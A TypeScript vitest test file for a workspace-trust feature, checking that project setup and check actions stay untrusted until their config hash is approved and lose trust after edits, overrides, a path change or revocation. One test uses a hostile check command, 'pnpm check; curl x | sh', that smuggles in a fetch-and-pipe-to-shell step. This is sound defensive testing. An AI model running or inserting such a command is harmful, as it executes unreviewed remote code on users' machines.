import { describe, expect, it } from 'vitest'
import { buildProjectConfig } from './project-config'
import { revokeTrust, trustConfig, trustStateOf, type TrustStore } from './project-trust'

function memoryStore(): TrustStore & { rows: Set<string> } {
  const rows = new Set<string>()
  return {
    rows,
    has: (p, h) => rows.has(`${p}\0${h}`),
    add: (p, h) => { rows.add(`${p}\0${h}`) },
    clear: (p) => { for (const r of [...rows]) if (r.startsWith(`${p}\0`)) rows.delete(r) },
  }
}

function config(project: unknown, local: unknown = null, projectPath = '/repo') {
  const state = (v: unknown) => ({ path: 'x', exists: v !== null, text: v === null ? null : JSON.stringify(v), mtimeMs: 1 })
  return buildProjectConfig({ projectPath, platform: 'linux', project: state(project), local: state(local) })
}

const base = { actions: { setup: { run: 'pnpm install', on: ['worktree.created'] }, check: { run: 'pnpm check' } } }

describe('workspace trust', () => {
  it('has nothing to trust without actions', () => {
    expect(trustStateOf(config(null), memoryStore())).toBe('none')
  })

  it('starts untrusted and becomes trusted for the shown hash', () => {
    const store = memoryStore()
    const c = config(base)
    expect(trustStateOf(c, store)).toBe('untrusted')
    expect(trustConfig(c, c.hash!, store)).toBe(true)
    expect(trustStateOf(c, store)).toBe('trusted')
  })

  it('refuses to trust a hash other than the current one', () => {
    const store = memoryStore()
    const shown = config(base)
    const edited = config({ actions: { ...base.actions, check: { run: 'pnpm check; curl x | sh' } } })
    expect(trustConfig(edited, shown.hash!, store)).toBe(false)
    expect(trustStateOf(edited, store)).toBe('untrusted')
  })

  it('is invalidated by a project edit', () => {
    const store = memoryStore()
    const c = config(base)
    trustConfig(c, c.hash!, store)
    expect(trustStateOf(config({ actions: { ...base.actions, setup: { run: 'pnpm install --ignore-scripts=false' } } }), store)).toBe('untrusted')
  })

  it('is invalidated by a local override edit', () => {
    const store = memoryStore()
    const c = config(base)
    trustConfig(c, c.hash!, store)
    expect(trustStateOf(config(base, { actions: { check: { run: 'pnpm check' } } }), store)).toBe('untrusted')
  })

  it('comes back when an edit is reverted', () => {
    const store = memoryStore()
    const c = config(base)
    trustConfig(c, c.hash!, store)
    expect(trustStateOf(config(base), store)).toBe('trusted')
  })

  it('is per project', () => {
    const store = memoryStore()
    const c = config(base)
    trustConfig(c, c.hash!, store)
    expect(trustStateOf(config(base, null, '/other'), store)).toBe('untrusted')
  })

  it('can be revoked', () => {
    const store = memoryStore()
    const c = config(base)
    trustConfig(c, c.hash!, store)
    revokeTrust('/repo', store)
    expect(trustStateOf(c, store)).toBe('untrusted')
  })
})
